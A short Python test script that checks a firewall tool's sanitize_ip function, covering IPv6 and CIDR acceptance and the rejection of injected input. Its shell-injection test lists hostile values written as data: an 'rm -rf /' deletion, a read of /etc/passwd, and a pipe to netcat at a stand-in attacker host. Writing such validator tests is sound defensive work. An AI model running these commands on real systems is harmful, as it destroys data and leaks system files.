"""Quick validation script to test critical fixes"""

import sys
from validators import sanitize_ip, validate_firewall_rule


def test_ipv6_support():
    """Test IPv6 support in sanitize_ip."""
    print("Testing IPv6 support...")

    test_cases = [
        ("2001:db8::1", True),
        ("::1", True),
        ("fe80::1", True),
        ("192.168.1.1", True),
        ("192.168.1.0/24", True),
        ("malicious'; DROP--", False),
    ]

    passed = 0
    failed = 0

    for ip, should_pass in test_cases:
        result = sanitize_ip(ip)
        if should_pass:
            if result:
                print(f"  PASS: {ip} -> {result}")
                passed += 1
            else:
                print(f"  FAIL: {ip} returned empty (expected valid)")
                failed += 1
        else:
            if not result:
                print(f"  PASS: {ip} correctly rejected")
                passed += 1
            else:
                print(f"  FAIL: {ip} -> {result} (expected empty)")
                failed += 1

    print(f"\nResults: {passed} passed, {failed} failed")
    return failed == 0


def test_shell_injection():
    """Test that shell injection is prevented."""
    print("\nTesting shell injection prevention...")

    malicious_ips = [
        "192.168.1.1; rm -rf /",
        "8.8.8.8 && cat /etc/passwd",
        "1.1.1.1 | nc attacker.com 4444",
    ]

    passed = 0
    for ip in malicious_ips:
        result = sanitize_ip(ip)
        if not result:
            print(f"  PASS: Blocked malicious input: {ip}")
            passed += 1
        else:
            print(f"  FAIL: Allowed malicious input: {ip} -> {result}")

    success = passed == len(malicious_ips)
    print(f"\nResults: {passed}/{len(malicious_ips)} blocked")
    return success


if __name__ == "__main__":
    print("=" * 60)
    print("VALIDATING CRITICAL FIXES")
    print("=" * 60)

    ipv6_ok = test_ipv6_support()
    injection_ok = test_shell_injection()

    print("\n" + "=" * 60)
    if ipv6_ok and injection_ok:
        print("ALL TESTS PASSED")
        sys.exit(0)
    else:
        print("SOME TESTS FAILED")
        sys.exit(1)
